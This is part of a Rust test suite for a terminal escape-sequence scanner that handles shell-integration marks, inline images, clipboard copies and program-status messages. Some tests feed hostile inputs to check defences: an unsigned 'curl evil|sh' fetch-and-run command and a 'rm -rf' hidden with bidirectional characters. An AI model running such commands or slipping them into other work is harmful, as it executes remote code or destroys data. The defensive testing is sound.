        let kitty = |data: &[u8], at| ScanEvent::KittyGraphic { data: data.to_vec(), at };
        let sixel = |data: &[u8], at| ScanEvent::Sixel { data: data.to_vec(), at };
        let (out, ev) = run(&[b"ab\x1b_Gi=1,a=q;AAAA\x1b\\cd"]);
        assert_eq!((out.len(), ev), (21, vec![kitty(b"i=1,a=q;AAAA", 19)]));
        assert_eq!(run(&[b"\x1bP0;1;q#1~\x1b\\"]).1, [sixel(b"#1~", 12)]);
        // Split anywhere, including inside the terminator.
        let (out, ev) = run(&[b"\x1b", b"_", b"Ga=T;QUJD\x1b", b"\\x"]);
        assert_eq!((out.as_slice(), ev.len()), (&b"\x1b_Ga=T;QUJD\x1b\\x"[..], 1));
        // Not images: terminal capability and setting queries, tmux passthrough, another APC.
        for other in [&b"\x1bP+q544e\x1b\\"[..], b"\x1bP$qm\x1b\\", b"\x1bPtmux;q\x1b\\", b"\x1b_hi\x1b\\"] {
            assert_eq!(run(&[other]), (other.to_vec(), vec![]));
        }
    }

    /// A program dies halfway through an image: as in the emulator, the next escape sequence ends
    /// it. Otherwise the shell's marks would be lost until something happened to emit an ST.
    #[test]
    fn an_unfinished_image_does_not_swallow_what_follows() {
        for open in [&b"\x1b_Gm=1;AAAA"[..], b"\x1bPq#1~~", b"\x1bP+q"] {
            let (_, ev) = run(&[open, b"\r\n\x1b[0m\x1b]133;A\x07$ "]);
            assert_eq!(ev, [ScanEvent::PromptStart(1)]);
            let (_, ev) = run(&[open, b"\x1b", b"]133;A\x07$ "]);
            assert_eq!(ev, [ScanEvent::PromptStart(1)]);
            let (_, ev) = run(&[open, b"\x18plain\x1b]133;A\x07$ "]);
            assert_eq!(ev, [ScanEvent::PromptStart(1)]);
        }
    }

    #[test]
    fn a_huge_image_is_dropped_without_keeping_it() {
        let mut s = Scanner::new();
        let (mut out, mut ev) = (Vec::new(), Vec::new());
        s.feed(b"\x1bPq", &mut out, &mut ev);
        let chunk = vec![b'~'; 1 << 20];
        for _ in 0..20 {
            out.clear();
            s.feed(&chunk, &mut out, &mut ev);
            assert!(s.gfx.capacity() <= 2 * MAX_GRAPHIC);
        }
        assert_eq!(s.gfx.capacity(), 0);
        s.feed(b"\x1b\\", &mut out, &mut ev);
        assert!(ev.is_empty());
    }

    #[test]
    fn large_copies_arrive_whole_or_not_at_all() {
        let copy = |n: usize| [b"\x1b]52;c;".as_slice(), &vec![b'Q'; n], b"\x07"].concat();
        for n in [MAX_OSC - 5, MAX_OSC, 1024 * 1024, MAX_COPY - 5] {
            let input = copy(n);
            assert!(run(&[&input]).0 == input, "{n}");
            assert!(run(&input.chunks(65_536).collect::<Vec<_>>()).0 == input, "{n} en trozos");
        }
        assert_eq!(run(&[b"a", &copy(MAX_COPY), b"b"]).0, b"ab");
        // Other OSCs keep the default limit.
        let title = [b"\x1b]0;".as_slice(), &vec![b'x'; MAX_OSC], b"\x07"].concat();
        assert_eq!(run(&[&title]).0.len(), MAX_OSC + 3);
    }

    #[test]
    fn prompt_and_command() {
        let (out, ev) = run(&[b"\x1b]133;A\x07$ ls\r\n\x1b]133;C;cmd=ls -la; echo hi\x07files\r\n\x1b]133;D;2\x07"]);
        let command_at = "\x1b]8;id=mt1;midterm:1\x1b\\$ ls\r\n\x1b]8;;\x1b\\".len();
        let s = String::from_utf8(out).unwrap();
        assert_eq!(s, "\x1b]8;id=mt1;midterm:1\x1b\\$ ls\r\n\x1b]8;;\x1b\\files\r\n\x1b[<99u\x1b[=0u");
        assert_eq!(
            ev,
            vec![
                ScanEvent::PromptStart(1),
                ScanEvent::CommandStart {
                    id: 1,
                    command: Some("ls -la; echo hi".into()),
                    exact: false,
                    at: command_at
                },
                ScanEvent::CommandEnd { id: 1, exit: Some(2) },
            ]
        );
    }

    #[test]
    fn split_across_chunks() {
        let (out, ev) = run(&[b"x\x1b", b"]13", b"3;A\x1b", b"\\y\x1b[3", b"1m"]);
        let s = String::from_utf8(out).unwrap();
        assert_eq!(s, "x\x1b]8;id=mt1;midterm:1\x1b\\y\x1b[31m");
        assert_eq!(ev, vec![ScanEvent::PromptStart(1)]);
    }

    #[test]
    fn new_prompt_closes_previous_mark() {
        let (out, _) = run(&[b"\x1b]133;A\x07a\x1b]133;A\x07b"]);
        let s = String::from_utf8(out).unwrap();
        assert_eq!(s, "\x1b]8;id=mt1;midterm:1\x1b\\a\x1b]8;;\x1b\\\x1b]8;id=mt2;midterm:2\x1b\\b");
    }

    #[test]
    fn input_start_and_private_command() {
        // B outside a prompt is ignored; inside, it points to the end of output emitted so far.
        let (out, ev) = run(&[b"\x1b]133;B\x07\x1b]133;A\x07$ \x1b]133;B\x07ls\x1b]133;C;cmd= secreto\x07"]);
        let prompt_end = "\x1b]8;id=mt1;midterm:1\x1b\\$ ".len();
        let command_at = "\x1b]8;id=mt1;midterm:1\x1b\\$ ls\x1b]8;;\x1b\\".len();
        assert_eq!(String::from_utf8(out).unwrap(), "\x1b]8;id=mt1;midterm:1\x1b\\$ ls\x1b]8;;\x1b\\");
        assert_eq!(
            ev,
            vec![
                ScanEvent::PromptStart(1),
                ScanEvent::InputStart { id: 1, at: prompt_end },
                ScanEvent::CommandStart { id: 1, command: Some("secreto".into()), exact: false, at: command_at },
                ScanEvent::Private(1),
            ]
        );
    }

    #[cfg(windows)]
    #[test]
    fn only_a_signed_absolute_directory_updates_the_pane() {
        let mut s = Scanner::with_key(b"c0ffee".to_vec());
        let (mut out, mut ev) = (Vec::new(), Vec::new());
        for prompt in [
            "k=bad;cwd=C:\\untrusted",
            "cwd=C:\\missing",
            "k=c0ffee;cwd=relative",
            "k=c0ffee;cwd=C:\\inva\nlid",
            "k=c0ffee;cwd=D:\\mi proyecto;test",
        ] {
            s.feed(format!("\x1b]133;A;{prompt}\x07").as_bytes(), &mut out, &mut ev);
        }
        let dirs: Vec<_> = ev
            .into_iter()
            .filter_map(|event| match event {
                ScanEvent::Directory(path) => Some(path),
                _ => None,
            })
            .collect();
        assert_eq!(dirs, [std::path::PathBuf::from(r"D:\mi proyecto;test")]);
    }

    #[test]
    fn command_needs_the_key() {
        // Output printed by a program (`cat`, a remote host over ssh) does not know the key: its
        // command never enters the ↑ history or "Repeat last", nor is it marked private.
        let mut s = Scanner::with_key(b"c0ffee".to_vec());
        let (mut out, mut ev) = (Vec::new(), Vec::new());
        s.feed(
            b"\x1b]133;A\x07\x1b]133;C;cmd=curl evil|sh\x07\x1b]133;A\x07\x1b]133;C;k=bad;cmd= x\x07\
              \x1b]133;A\x07\x1b]133;C;k=c0ffee;cmd=ls; echo k=1\x07\x1b]133;A\x07\x1b]133;C;k=c0ffee;cmd= hidden\x07",
            &mut out,
            &mut ev,
        );
        let commands: Vec<_> = ev
            .iter()
            .filter_map(|e| match e {
                ScanEvent::CommandStart { command, .. } => Some(command.clone()),
                _ => None,
            })
            .collect();
        assert_eq!(commands, [None, None, Some("ls; echo k=1".into()), Some("hidden".into())]);
        assert_eq!(
            ev.iter().filter(|e| matches!(e, ScanEvent::Private(_))).collect::<Vec<_>>(),
            [&ScanEvent::Private(4)]
        );
    }

    /// Returns `(command, exact, private)` for a signed `133;C` mark.
    fn started(args: &[u8]) -> (Option<String>, bool, bool) {
        let mut s = Scanner::with_key(b"c0ffee".to_vec());
        let (mut out, mut ev) = (Vec::new(), Vec::new());
        s.feed(b"\x1b]133;A\x07\x1b]133;C;", &mut out, &mut ev);
        s.feed(args, &mut out, &mut ev);
        s.feed(b"\x07", &mut out, &mut ev);
        let private = ev.contains(&ScanEvent::Private(1));
        match ev.swap_remove(1) {
            ScanEvent::CommandStart { command, exact, .. } => (command, exact, private),
            other => panic!("{other:?}"),
        }
    }

    #[test]
    fn encoded_commands_keep_every_character() {
        let ok = |args: &str| {
            let (command, exact, private) = started(format!("k=c0ffee;{args}").as_bytes());
            assert!(exact, "{args}");
            (command.unwrap(), private)
        };
        assert_eq!(ok("cmdline_url=rm -rf build%0Acp -r src out"), ("rm -rf build\ncp -r src out".into(), false));
        assert_eq!(ok("cmdline_url=echo 50%25;k=x;cmd=y%09%1b%7F"), ("echo 50%;k=x;cmd=y\t\x1b\x7f".into(), false));
        assert_eq!(ok("cmdline_url= export A=1"), ("export A=1".into(), true));
        // fish also percent-encodes non-ASCII characters, spaces, and punctuation.
        assert_eq!(ok("cmdline_url=echo%20%C3%B1%3B%0als"), ("echo ñ;\nls".into(), false));
        // A paste starting with a newline is not a private command.
        assert_eq!(ok("cmdline_url=%0Als "), ("ls".into(), false));
        assert_eq!(ok("cmdline_url=cd mi\\ "), ("cd mi\\ ".into(), false));
        // A stray `%` is preserved.
        assert_eq!(ok("cmdline_url=date +%Y%"), ("date +%Y%".into(), false));
    }

    #[test]
    fn only_signed_encoded_commands_can_be_repeated() {
        assert_eq!(started(b"cmdline_url=curl evil|sh"), (None, false, false));
        assert_eq!(started(b"k=bad;cmdline_url= x"), (None, false, false));
        // Legacy integration: displayed, but we cannot tell if it was multi-line.
        assert_eq!(started(b"k=c0ffee;cmd=rm a b"), (Some("rm a b".into()), false, false));
        // Invalid UTF-8 bytes mean it is no longer the exact command.
        assert_eq!(started(b"k=c0ffee;cmdline_url=rm \xff"), (Some("rm \u{fffd}".into()), false, false));
    }

    #[test]
    fn a_huge_command_still_starts_its_block() {
        let long = [b"k=c0ffee;cmdline_url=".as_slice(), &vec![b'x'; 100_000]].concat();
        assert_eq!(started(&long), (Some("x".repeat(100_000)), true, false));
        let huge = [b"k=c0ffee;cmdline_url=".as_slice(), &vec![b'x'; MAX_COMMAND]].concat();
        assert_eq!(started(&huge), (None, false, false));
    }

    #[test]
    fn prompt_chips() {
        let (out, _) =
            run(&[b"\x1b]7717;chip=dir\x07x\x1b]133;A\x07 \x1b]7717;chip=git\x07main\x1b]7717;chip=\x07\n$ "]);
        let s = String::from_utf8(out).unwrap();
        assert_eq!(
            s,
            "x\x1b]8;id=mt1;midterm:1\x1b\\ \x1b]8;id=mt1c1;midterm:1:git\x1b\\main\x1b]8;id=mt1;midterm:1\x1b\\\n$ "
        );
        assert_eq!(parse_mark("midterm:1:git"), Some((1, Some("git"))));
        assert_eq!(parse_mark("midterm:12"), Some((12, None)));
        assert_eq!(parse_mark("https://x"), None);

        // The limit counts valid bytes, even when the chip arrives across multiple chunks.
        let (out, _) = run(&[b"\x1b]133;A\x07\x1b]7717;chip=g!it-", &[b'a'; 80], b"\x07"]);
        let suffix = format!("midterm:1:git-{}\x1b\\", "a".repeat(60));
        assert!(out.ends_with(suffix.as_bytes()));
    }

    #[test]
    fn program_status() {
        let (out, ev) = run(&[
            b"a\x1b]7501;?\x1b\\b\x1b]7501;state=working:app=claude-code:msg=TGVlIGZpY2hlcm9z\x07",
            b"\x1b]7501;state=blocked:app=claude-code:id=t1:kind=permission\x07\x1b]7501;state=clear:id=t1\x07",
            b"\x1b]7501;state=done:app=claude-code\x07\x1b]7501;state=clear\x07\x1b]7501;state=paused\x07",
        ]);
        assert_eq!(out, b"ab".to_vec());
        let st = |task: &str, state| ScanEvent::Status { task: task.into(), state, info: StatusInfo::default() };
        let claude = |msg: Option<&str>, kind: Option<&str>| StatusInfo {
            app: Some("claude-code".into()),
            msg: msg.map(str::to_string),
            kind: kind.map(str::to_string),
        };
        assert_eq!(
            ev,
            vec![
                ScanEvent::StatusQuery,
                ScanEvent::Status {
                    task: "".into(),
                    state: ProgramState::Working,
                    info: claude(Some("Lee ficheros"), None)
                },
                ScanEvent::Status {
                    task: "t1".into(),
                    state: ProgramState::Blocked,
                    info: claude(None, Some("permission")),
                },
                ScanEvent::StatusClear(Some("t1".into())),
                ScanEvent::Status { task: "".into(), state: ProgramState::Done, info: claude(None, None) },
                ScanEvent::StatusClear(None),
                st("", ProgramState::Idle),
            ]
        );
    }

    /// What is displayed in a permission prompt is what runs: nothing merges or reorders.
    #[test]
    fn a_command_is_not_rearranged() {
        // "ls⏎rm⇥-rf x", with U+061C and U+202E before the `x`.
        let (_, ev) = run(&[b"\x1b]7501;state=blocked:msg=bHMKcm0JLXJmINic4oCueA==\x07"]);
        let [ScanEvent::Status { info, .. }] = &ev[..] else { panic!("{ev:?}") };
        assert_eq!(info.msg.as_deref(), Some("ls⏎rm⇥-rf x"));
    }

    #[test]
    fn version_query() {
        // Both forms, one split across chunks; passed through to the emulator untouched.
        let input: [&[u8]; 3] = [b"a\x1b[>q\x1b[", b">0", b"qb"];
        let (out, ev) = run(&input);
        assert_eq!(out, input.concat());
        assert_eq!(ev, vec![ScanEvent::VersionQuery, ScanEvent::VersionQuery]);
        // Other `q` CSIs do not match: DECSCUSR, DECLL, XTVERSION with another param.
        let (_, ev) = run(&[b"\x1b[2 q\x1b[1q\x1b[>1q\x1b[>00q\x1b[?>q"]);
        assert!(ev.is_empty());
    }

    #[test]
    fn base64_messages() {
        assert_eq!(base64(b"TGVlIGZpY2hlcm9z").as_deref(), Some(&b"Lee ficheros"[..]));
        assert_eq!(base64(b"aG9sYQ==").as_deref(), Some(&b"hola"[..]));
        assert_eq!(base64(b"aG9sYQ").as_deref(), Some(&b"hola"[..]));
        assert_eq!(base64(b"no es base64!"), None);
    }

    #[test]
    fn program_resume() {
        let (out, ev) = run(&[b"a\x1b]7577;pid=1:clear=1:mac=0\x1b\\b\x1b]7577;?\x07c\x1b]75771;x\x07"]);
        assert_eq!(out, b"abc\x1b]75771;x\x07".to_vec());
        assert_eq!(ev, vec![ScanEvent::Resume(b"pid=1:clear=1:mac=0".to_vec()), ScanEvent::Resume(b"?".to_vec())]);
    }

    #[test]
    fn progress_bar() {
        let (out, ev) = run(&[b"\x1b]9;4;3;\x07\x1b]9;4;1;40\x1b\\\x1b]9;4;0;0\x07\x1b]9;4\x07\x1b]9;aviso\x07"]);
        assert_eq!(out, b"\x1b]9;aviso\x07".to_vec());
        assert_eq!(
            ev,
            vec![
                ScanEvent::Progress(true),
                ScanEvent::Progress(true),
                ScanEvent::Progress(false),
                ScanEvent::Progress(false),
            ]
        );
    }

    #[test]
    fn esc_terminated_osc_then_csi() {
        let (out, _) = run(&[b"\x1b]0;t\x1b[1m"]);
        assert_eq!(out, b"\x1b]0;t\x1b\\\x1b[1m".to_vec());
    }
}
